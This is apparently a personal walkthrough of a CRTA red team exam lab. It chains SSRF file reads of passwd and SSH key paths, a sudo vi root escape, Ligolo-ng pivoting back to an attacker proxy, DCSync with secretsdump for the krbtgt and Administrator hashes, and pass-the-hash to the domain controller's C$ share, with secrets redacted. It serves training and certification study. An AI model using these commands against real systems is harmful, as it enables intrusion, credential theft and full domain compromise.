# CRTA Exam Journey — Complete Walkthrough

## Introduction

The CRTA (Certified Red Team Analyst) exam by CyberWarFare Labs is a fully hands-on red team assessment. The examination requires practical exploitation, enumeration, privilege escalation, network pivoting, Active Directory enumeration, credential abuse, and lateral movement.

The exam consists of a live VPN-connected environment. Starting from an externally accessible target, the objective is to compromise the initial machine, escalate privileges, discover and access an internal network, identify Active Directory infrastructure, and ultimately retrieve the final objective from the Domain Controller.

This write-up documents the complete attack chain I followed during my CRTA exam journey — from initial reconnaissance to the final objective.

The biggest lesson I learned throughout this journey was that red teaming is not about blindly running tools or memorizing commands. Every phase requires understanding the environment, interpreting the information discovered, and deciding what to investigate next.

> **Disclaimer:** This write-up was created after successfully completing the examination. Credentials, password hashes, sensitive employee information, and final answers have been redacted. The purpose of this write-up is to document my methodology and learning experience.

---

## Exam Environment

```text
VPN Scope:          172.26.10.0/24
Gateway:            172.26.10.1
Initial Target:     172.26.10.11
Internal Network:   10.10.10.0/24
Internal Web Host:  10.10.10.20
Domain Controller:  10.10.10.100
Domain:             ent.corp
```

The environment was accessed through an OpenVPN configuration provided for the exam.

After connecting to the VPN, the assessment began as a black-box engagement.

---

## Methodology Overview

The complete attack lifecycle followed this path:

```text
Reconnaissance
        ↓
Web Application Enumeration
        ↓
SSRF / Local File Read
        ↓
Credential Discovery
        ↓
SSH Initial Access
        ↓
Linux Privilege Escalation
        ↓
Root Access
        ↓
Docker and Application Enumeration
        ↓
Internal Network Discovery
        ↓
Ligolo-ng Pivoting
        ↓
Internal Web Enumeration
        ↓
Active Directory Credential Discovery
        ↓
Domain Controller Enumeration
        ↓
SMB and LDAP Enumeration
        ↓
SYSVOL Investigation
        ↓
DCSync
        ↓
Administrator Hash
        ↓
Pass-the-Hash
        ↓
Final Objective
```

---

# Phase 1 — Reconnaissance

## Network Discovery

After connecting to the VPN, I first checked my interfaces and routing table.

```bash
ip -br addr
```

```bash
ip route
```

The next step was identifying reachable systems inside the VPN range.

```bash
nmap -sn 172.26.10.0/24
```

The primary target identified for further enumeration was:

```text
172.26.10.11
```

---

## Port Scanning

I performed a full TCP port scan against the target.

```bash
sudo nmap -Pn -p- --min-rate 1000 172.26.10.11 -oA initial_full
```

After identifying the open ports, I performed targeted service and default-script enumeration.

```bash
sudo nmap -Pn -sV -sC \
-p <OPEN_PORTS> \
172.26.10.11 \
-oA targeted
```

The target exposed services including:

```text
SSH
Python/Werkzeug web application
Node.js/Express web application
```

The web applications became the primary attack surface.

---

# Phase 2 — Web Application Analysis

## Web Service Enumeration

I manually inspected the discovered HTTP services using `curl` and a browser.

```bash
curl -i http://172.26.10.11:<WEB_PORT>/
```

```bash
curl -i http://172.26.10.11:<PYTHON_PORT>/
```

One of the applications exposed functionality that accepted a URL and fetched the requested resource.

The interesting endpoint followed this pattern:

```text
/fetch?url=
```

I tested the endpoint with a normal HTTP resource first.

```bash
curl \
"http://172.26.10.11:<PYTHON_PORT>/fetch?url=http://127.0.0.1/"
```

The application fetched server-side resources, indicating SSRF-style behavior.

---

## SSRF to Local File Read

The next step was testing whether the application accepted the `file://` URI scheme.

Because the application was running inside a container with the host filesystem exposed through a mounted path, I tested:

```bash
curl \
"http://172.26.10.11:<PYTHON_PORT>/fetch?url=file:///hostfs/etc/passwd"
```

The request successfully returned the host machine's `/etc/passwd` file.

Reviewing the output revealed an interactive user:

```text
app-admin
```

I continued investigating potentially useful host files through the vulnerable endpoint.

Example:

```bash
curl \
"http://172.26.10.11:<PYTHON_PORT>/fetch?url=file:///hostfs/home/app-admin/.ssh/id_rsa"
```

I also inspected application configuration locations through the same file-read primitive.

```bash
curl \
"http://172.26.10.11:<PYTHON_PORT>/fetch?url=file:///hostfs/etc/<CONFIG_FILE>"
```

This phase eventually led to the discovery of valid credentials for the `app-admin` account.

```text
Username: app-admin
Password: [REDACTED]
```

---

# Phase 3 — Initial Access via SSH

With valid credentials discovered through the vulnerable application path, I tested SSH access.

```bash
ssh app-admin@172.26.10.11
```

Authentication was successful and I obtained a shell on the target.

I confirmed my current context.

```bash
whoami
```

Output:

```text
app-admin
```

I checked the current directory.

```bash
pwd
```

Output:

```text
/home/app-admin
```

I continued with basic situational awareness.

```bash
id
```

```bash
hostname
```

```bash
ls -la
```

```bash
ip -br addr
```

```bash
ip route
```

At this point, I had initial access as a normal Linux user.

---

# Phase 4 — Linux Privilege Escalation

## Checking Sudo Permissions

One of the first privilege-escalation checks after obtaining a Linux shell was:

```bash
sudo -l
```

The account was allowed to execute:

```text
/usr/bin/vi
```

with elevated privileges.

This was a direct privilege-escalation opportunity.

---

## vi to Root Shell

I started `vi` through sudo.

```bash
sudo /usr/bin/vi
```

From inside `vi`, I executed a shell escape:

```vim
:!/bin/bash
```

After exiting into the shell, I verified my privilege level.

```bash
whoami
```

Output:

```text
root
```

The privilege escalation was successful.

I now had full root access to the initial Linux target.

---

# Phase 5 — Post-Exploitation and Application Investigation

After obtaining root access, I started deeper host enumeration.

```bash
ls -la /root
```

I discovered an application directory:

```text
/root/hot
```

I navigated to it.

```bash
cd /root/hot
```

```bash
pwd
```

Output:

```text
/root/hot
```

I listed the application contents.

```bash
ls -la
```

The directory contained:

```text
hothost-agent/
LICENSE
README.md
server/
```

I recursively listed the important files.

```bash
find . -maxdepth 4 -type f -print
```

This revealed the Node.js backend source code, frontend files, plugins, configuration files, and Docker-related files.

Some of the interesting locations included:

```text
server/src/
server/frontend/
server/frontend/public/
server/frontend/src/
```

---

## Reading the Application Documentation

I inspected the project README.

```bash
cat README.md
```

The application was identified as HotHost, a lightweight monitoring application for servers and HTTP endpoints.

The README also documented default development credentials, Docker deployment information, application ports, and storage locations.

This gave useful context for the next enumeration steps.

---

## Docker Enumeration

I checked running containers.

```bash
docker ps
```

I then inspected the application container mounts.

```bash
docker inspect hot --format '{{json .Mounts}}'
```

The result showed a bind mount:

```text
Source:      /www/hothostdata
Destination: /var/lib/hothost/data
```

For a cleaner view:

```bash
docker inspect hot \
--format '{{range .Mounts}}{{println "TYPE:" .Type "SOURCE:" .Source "DEST:" .Destination}}{{end}}'
```

I then listed files inside the application's `/var/lib` directory.

```bash
docker exec hot \
sh -c 'find /var/lib -type f 2>/dev/null'
```

Interesting files included:

```text
/var/lib/hothost/data/hothost.json
/var/lib/hothost/data/process/...
/var/lib/hothost/jwt
```

---

## Inspecting hothost.json

I read the host-side bind-mounted configuration file.

```bash
cat /www/hothostdata/hothost.json
```

I also confirmed the same file from inside the container.

```bash
docker exec hot \
sh -c 'cat /var/lib/hothost/data/hothost.json'
```

The configuration contained an administrator account and a stored password hash.

```text
Username: admin
Hash: [REDACTED]
```

The exam required processing one of the discovered values in a specific format.

The conversion pattern used was:

```bash
echo '<REDACTED_HEX_VALUE>' | xxd -r -p | base64
```

An important lesson from this task was understanding the difference between:

```text
Base64(hexadecimal text)
```

and:

```text
Base64(binary representation of hexadecimal data)
```

The expected answer required decoding the hexadecimal value into raw bytes before Base64 encoding.

---

## Source Code Analysis

I searched the source code for interesting strings.

```bash
grep -RniE \
'password|passwd|secret|token|credential|db.?pass|database.?pass|DB_PASSWORD|DB_PASS' \
/root/hot \
/www \
2>/dev/null
```

One interesting source-code clue was discovered by checking context around `secretToken`.

```bash
grep -Rni -B5 -A15 \
'secretToken' \
/root/hot/server/src
```

The source revealed a custom route similar to:

```text
/pug
```

and a clue pointing toward additional monitoring and system-file investigation.

I also searched for database-related strings.

```bash
grep -RniE \
'db.?pass|database.?pass|DB_PASSWORD|DB_PASS' \
/root/hot/server/src \
/www \
2>/dev/null
```

Further source inspection revealed a frontend CSS asset containing database-related values.

```bash
grep -Rni -B10 -A10 \
'db-pass' \
/root/hot/server/frontend \
2>/dev/null
```

The interesting file was:

```text
/root/hot/server/frontend/public/assets/dummy.css
```

The corresponding web directory was:

```text
assets
```

The file contained database connection-style values.

Sensitive values are redacted from this write-up.

One of the exam tasks required Base64 encoding the discovered password string.

The correct pattern was:

```bash
echo -n '<REDACTED_PASSWORD>' | base64
```

The `-n` option was important because normal `echo` adds a newline character.

This phase reinforced a useful lesson:

> Always understand exactly what data the question asks you to transform. Encoding a hash, raw binary hash bytes, a password string, and a `username:password` pair all produce different Base64 results.

---

# Phase 6 — Internal Network Discovery

After completing local host and application enumeration, I investigated network connectivity from the compromised Linux host.

I checked interfaces and routes again.

```bash
ip -br addr
```

```bash
ip route
```

I tested connectivity to an internal system.

```bash
ping -c 2 10.10.10.20
```

I also performed a quick TCP connectivity test against common ports.

```bash
for p in 22 80 443 445 3389 5985 5986; do
  timeout 2 bash -c "</dev/tcp/10.10.10.20/$p" 2>/dev/null &&
  echo "[+] $p OPEN"
done
```

Port 80 was reachable from the compromised host.

However, the `10.10.10.0/24` network was not directly reachable from my Kali machine through the original VPN route.

A network pivot was required.

---

# Phase 7 — Network Pivoting with Ligolo-ng

I used Ligolo-ng to route traffic from Kali through the compromised Linux host into the internal network.

The traffic path was:

```text
Kali
  ↓
Ligolo Proxy
  ↓
Ligolo Agent on app-server
  ↓
10.10.10.0/24 Internal Network
```

---

## Creating the Ligolo Interface

On Kali, I created a TUN interface.

```bash
sudo ip tuntap add user anji mode tun ligolo
```

I brought the interface up.

```bash
sudo ip link set ligolo up
```

I checked the interface.

```bash
ip link show ligolo
```

Initially, route conflicts needed to be handled because the internal range already had a route through the VPN interface.

I checked the existing route.

```bash
ip route | grep 10.10.10
```

The conflicting route was removed.

```bash
sudo ip route del 10.10.10.0/24 dev tun0
```

I then added the internal network through the Ligolo interface.

```bash
sudo ip route add 10.10.10.0/24 dev ligolo
```

I verified the route.

```bash
ip route | grep 10.10.10
```

---

## Starting the Ligolo Proxy

On Kali:

```bash
sudo ./proxy -selfcert -laddr 0.0.0.0:443
```

---

## Starting the Ligolo Agent

The agent was transferred to the compromised Linux host and connected back to the Kali proxy.

```bash
./agent \
-connect <KALI_VPN_IP>:443 \
-ignore-cert
```

The Ligolo proxy showed the agent connection.

Inside the Ligolo console:

```text
session
```

I selected the connected `root@app-server` session.

Then:

```text
start
```

This started the tunnel.

I verified routing from another Kali terminal.

```bash
ip route get 10.10.10.20
```

The internal traffic was now routed through:

```text
dev ligolo
```

The internal network was accessible from Kali.

---

# Phase 8 — Internal Web Enumeration

I started with a targeted scan against the discovered internal host.

```bash
sudo nmap -Pn -sT \
--top-ports 1000 \
--max-retries 2 \
10.10.10.20 \
-oA internal20
```

The scan identified:

```text
80/tcp open http
```

I inspected the web server.

```bash
curl -i http://10.10.10.20/
```

Further web enumeration revealed an `elfinder` directory.

```bash
curl -i http://10.10.10.20/elfinder/
```

The server returned an Apache directory listing.

Interesting entries included:

```text
Changelog
README.md
elfinder.html
files/
php/
js/
css/
```

The `files` directory was particularly interesting.

I inspected an exposed resource:

```bash
curl -s \
http://10.10.10.20/elfinder/files/AD_Resources.txt
```

The file contained Active Directory synchronization service credentials.

```text
Domain User: sync_user@ent.corp
Password: [REDACTED]
```

This was the key transition from internal web enumeration to Active Directory exploitation.

---

# Phase 9 — Active Directory Discovery

With domain credentials discovered, I scanned the internal network for common Active Directory services.

```bash
nmap -Pn -sT \
-p 53,88,135,139,389,445,464,636,3268,3269,3389,5985 \
10.10.10.0/24 \
--open \
--max-retries 1 \
-oA ad_discovery
```

A system at:

```text
10.10.10.100
```

exposed the typical Domain Controller service combination:

```text
53/tcp    DNS
88/tcp    Kerberos
135/tcp   MSRPC
139/tcp   NetBIOS
389/tcp   LDAP
445/tcp   SMB
464/tcp   Kerberos Password Change
636/tcp   LDAPS
3268/tcp  Global Catalog LDAP
3269/tcp  Global Catalog LDAPS
5985/tcp  WinRM
```

The system was identified as:

```text
Hostname: ENT-DC
Domain:   ent.corp
```

---

# Phase 10 — Credential Validation and SMB Enumeration

I validated the discovered domain credentials against SMB.

```bash
nxc smb 10.10.10.100 \
-u sync_user \
-p '<REDACTED_PASSWORD>'
```

Authentication succeeded.

```text
[+] ent.corp\sync_user:[REDACTED]
```

I enumerated accessible SMB shares.

```bash
nxc smb 10.10.10.100 \
-u sync_user \
-p '<REDACTED_PASSWORD>' \
--shares
```

The account had read access to:

```text
IPC$
NETLOGON
SYSVOL
```

I also tested WinRM access.

```bash
nxc winrm 10.10.10.100 \
-u sync_user \
-p '<REDACTED_PASSWORD>'
```

WinRM authentication was unsuccessful for this account.

This was an important reminder:

> Valid domain credentials do not automatically provide interactive access through every available protocol.

---

# Phase 11 — Active Directory Enumeration

## AS-REP Roasting Check

I tested whether any accounts were configured without Kerberos pre-authentication.

```bash
nxc ldap 10.10.10.100 \
-u sync_user \
-p '<REDACTED_PASSWORD>' \
--asreproast asrep.txt
```

Result:

```text
No entries found
```

No AS-REP roastable users were discovered.

---

## Kerberoasting Check

I checked for service accounts with useful Service Principal Names.

```bash
nxc ldap 10.10.10.100 \
-u sync_user \
-p '<REDACTED_PASSWORD>' \
--kerberoasting kerberoast.txt
```

No useful Kerberoastable accounts were returned.

Instead of repeatedly attempting the same attack, I moved to direct LDAP and permission-oriented enumeration.

---

## LDAP Account Inspection

I queried the `sync_user` account directly.

```bash
ldapsearch -x \
-H ldap://10.10.10.100 \
-D 'sync_user@ent.corp' \
-w '<REDACTED_PASSWORD>' \
-b 'DC=ent,DC=corp' \
'(sAMAccountName=sync_user)' \
dn memberOf userAccountControl servicePrincipalName
```

This confirmed the account object and allowed inspection of important attributes such as:

```text
Distinguished Name
Group Membership
userAccountControl
servicePrincipalName
```

At this stage, the account's effective privileges became more important than whether it had interactive WinRM access.

---

# Phase 12 — SYSVOL Enumeration

The account had read access to SYSVOL, so I connected using `smbclient`.

```bash
smbclient //10.10.10.100/SYSVOL \
-U 'ent.corp/sync_user%<REDACTED_PASSWORD>'
```

Inside the SMB session:

```text
recurse ON
```

```text
prompt OFF
```

```text
ls
```

The domain policy structure contained:

```text
ent.corp/
Policies/
scripts/
GPT.INI
Registry.pol
GptTmpl.inf
```

I retrieved and inspected the policy file.

```bash
strings -el Registry.pol
```

I also checked normal ASCII strings.

```bash
strings Registry.pol
```

The policy contained EFS certificate-related information and Administrator-related certificate metadata.

This stage was useful for understanding the domain policy environment, although the primary attack path ultimately came from the privileges of the discovered synchronization account.

---

# Phase 13 — DCSync Attack

The `sync_user` account had sufficient directory replication privileges to perform DCSync.

Instead of immediately dumping every domain account, I targeted the accounts needed for the attack path.

---

## Extracting the krbtgt Hash

```bash
impacket-secretsdump \
'ent.corp/sync_user:<REDACTED_PASSWORD>@10.10.10.100' \
-just-dc-user krbtgt
```

The DRSUAPI method successfully returned the `krbtgt` account material.

```text
krbtgt:502:LM_HASH:[REDACTED_NT_HASH]:::
```

Kerberos keys were also returned.

All hashes and keys are intentionally redacted.

---

## Extracting the Administrator Hash

I then targeted the Domain Administrator account.

```bash
impacket-secretsdump \
'ent.corp/sync_user:<REDACTED_PASSWORD>@10.10.10.100' \
-just-dc-user Administrator
```

The operation successfully returned the Administrator NTLM material.

```text
Administrator:500:LM_HASH:[REDACTED_NT_HASH]:::
```

At this stage, I had the authentication material needed for the final lateral movement step.

---

# Phase 14 — Pass-the-Hash to Administrator Access

With the Administrator NT hash obtained through the authorized DCSync operation, I used Pass-the-Hash authentication against the Domain Controller's administrative SMB share.

```bash
smbclient //10.10.10.100/C$ \
-U 'Administrator' \
--pw-nt-hash <ADMINISTRATOR_NT_HASH>
```

Authentication succeeded without knowing the Administrator plaintext password.

---

## Retrieving the Final Objective

Inside the SMB session, I navigated to the Administrator Desktop.

```text
smb: \> cd Users\Administrator\Desktop
```

I listed the directory contents.

```text
smb: \Users\Administrator\Desktop\> ls
```

The objective file was present.

I downloaded it.

```text
smb: \Users\Administrator\Desktop\> get secret.xml.txt
```

Back on Kali:

```bash
ls -lh secret.xml.txt
```

I inspected the retrieved file.

```bash
cat secret.xml.txt
```

The file contained the final objective data.

Sensitive employee information and other protected contents are intentionally not reproduced in this write-up.

The final objective was complete.

---

# Complete Attack Chain

The complete path I followed during the examination was:

```text
172.26.10.11
        │
        │ Nmap Enumeration
        ▼
Web Applications
        │
        │ /fetch Endpoint
        ▼
SSRF / Local File Read
        │
        │ Host Filesystem Access
        ▼
app-admin Credentials
        │
        │ SSH
        ▼
app-admin Shell
        │
        │ sudo -l
        ▼
sudo vi Misconfiguration
        │
        │ Shell Escape
        ▼
root@app-server
        │
        ├── Docker Enumeration
        ├── HotHost Investigation
        ├── hothost.json
        ├── Source Code Analysis
        └── Frontend Asset Investigation
        │
        ▼
Internal Network Discovery
        │
        │ Ligolo-ng
        ▼
10.10.10.0/24
        │
        ▼
10.10.10.20
        │
        │ HTTP Enumeration
        ▼
/elfinder/
        │
        ▼
/elfinder/files/AD_Resources.txt
        │
        │ Domain Credentials
        ▼
sync_user@ent.corp
        │
        ▼
10.10.10.100
ENT-DC
        │
        ├── SMB Enumeration
        ├── LDAP Enumeration
        ├── SYSVOL Investigation
        ├── AS-REP Roasting Check
        └── Kerberoasting Check
        │
        ▼
Replication Privileges
        │
        │ DCSync
        ▼
krbtgt + Administrator Authentication Material
        │
        │ Pass-the-Hash
        ▼
C$ Administrative Share
        │
        ▼
Administrator Desktop
        │
        ▼
secret.xml.txt
        │
        ▼
Exam Objective Complete
```

---

# Key Lessons Learned

## 1. Enumeration Is More Important Than Exploitation

The attack path was not based on using one powerful exploit.

Each stage came from a small piece of information discovered during enumeration:

```text
Web parameter
    ↓
File read
    ↓
Linux user
    ↓
Credentials
    ↓
SSH access
    ↓
sudo permission
    ↓
Root access
    ↓
Internal network
    ↓
Exposed web file
    ↓
Domain credentials
    ↓
Replication privileges
    ↓
DCSync
    ↓
Pass-the-Hash
```

The complete compromise happened by connecting these findings together.

---

## 2. Understand Why a Command Is Being Used

One of my biggest improvements during the CRTA journey was moving away from memorizing command sequences.

For every action, I learned to ask:

```text
What information do I have?

What does this information tell me?

What am I trying to discover next?

Which protocol or tool can answer that question?

How does the result change my next step?
```

This mindset was more valuable than memorizing a long list of commands.

---

## 3. Pivoting Is About Routing, Not Just Running a Tool

During the Ligolo-ng phase, I learned that successfully connecting an agent does not automatically mean the internal network is accessible.

The complete process required:

```text
Create TUN interface
        ↓
Bring interface up
        ↓
Check existing routes
        ↓
Remove conflicting route
        ↓
Add internal subnet through Ligolo
        ↓
Start proxy
        ↓
Connect agent
        ↓
Select session
        ↓
Start tunnel
        ↓
Verify route
        ↓
Test internal access
```

The most useful verification command was:

```bash
ip route get 10.10.10.20
```

This confirmed exactly which interface Linux would use for the target.

---

## 4. Failed Techniques Are Still Information

Not every technique produced useful results.

During Active Directory enumeration:

```text
AS-REP Roasting → No entries found

Kerberoasting → No useful records

WinRM → Authentication not permitted
```

These results did not mean the attack path was over.

They meant I needed to investigate:

```text
LDAP attributes
SMB access
SYSVOL
Account privileges
Replication rights
```

The successful path came from understanding the domain account's privileges rather than forcing an attack technique that did not apply.

---

## 5. Credentials Must Be Evaluated, Not Just Tested

When credentials are discovered, the process should not stop after checking whether they can log in.

The important questions are:

```text
Where are these credentials valid?

Which protocols accept them?

Which resources can the account read?

What groups or privileges does the account have?

Can the account perform sensitive directory operations?

Can the credentials enable lateral movement?
```

The `sync_user` account demonstrated this clearly.

It did not provide WinRM access, but its directory replication privileges were far more powerful.

---

## 6. Troubleshooting Is Part of the Assessment

Throughout the journey, I encountered:

```text
Slow Nmap scans
Filtered ports
Ligolo route conflicts
Ligolo connection resets
SMB timeouts
Failed WinRM access
No AS-REP roastable users
No useful Kerberoastable users
Misleading application strings
Encoding-format mistakes
```

The solution was to identify which layer was failing:

```text
Network connectivity?

Routing?

Service availability?

Authentication?

Authorization?

Command syntax?

Data interpretation?

Answer format?
```

This was one of the most valuable parts of the entire experience.

---

# Tools Used

| Tool | Purpose |
|---|---|
| Nmap | Network discovery and service enumeration |
| curl | HTTP interaction and web enumeration |
| SSH | Initial remote access |
| vi | Privilege-escalation path in the lab |
| Docker CLI | Container, mount, and application enumeration |
| grep | Source-code and configuration searching |
| strings | Policy and binary string inspection |
| Ligolo-ng | Internal network pivoting |
| NetExec | SMB, LDAP, and WinRM validation |
| ldapsearch | Direct LDAP account inspection |
| smbclient | SMB enumeration and Pass-the-Hash access |
| Impacket secretsdump | Authorized DCSync testing |
| xxd | Hexadecimal-to-binary conversion |
| base64 | Required data encoding |

---

# Conclusion

The CRTA practical examination was one of the most useful hands-on experiences in my red team learning journey.

The assessment required more than running individual tools. The real challenge was understanding how each finding connected to the next stage of the attack.

The complete journey involved:

```text
External Enumeration
Web Application Analysis
SSRF
Local File Read
Credential Discovery
SSH Access
Linux Privilege Escalation
Root-Level Enumeration
Docker Investigation
Source-Code Analysis
Internal Network Discovery
Ligolo-ng Pivoting
Internal Web Enumeration
Active Directory Enumeration
SMB
LDAP
SYSVOL
DCSync
Pass-the-Hash
Lateral Movement
Final Objective Retrieval
```

My biggest takeaway from the journey is:

> Red teaming is not about knowing the largest number of commands. It is about knowing what question you are trying to answer, choosing the right technique to answer it, understanding the result, and using that information to find the next attack path.

Completing the CRTA examination gave me a much clearer understanding of how web exploitation, Linux privilege escalation, network pivoting, and Active Directory attacks connect together in a complete red team operation.

This is one milestone in my offensive security journey, and I plan to continue developing deeper skills in:

- Red Teaming
- Penetration Testing
- Active Directory Security
- Web Application Security
- Kerberos Security
- Network Pivoting
- Windows and Linux Privilege Escalation
- Adversary Simulation

🚀 **Keep Enumerating. Keep Learning. Keep Improving.**
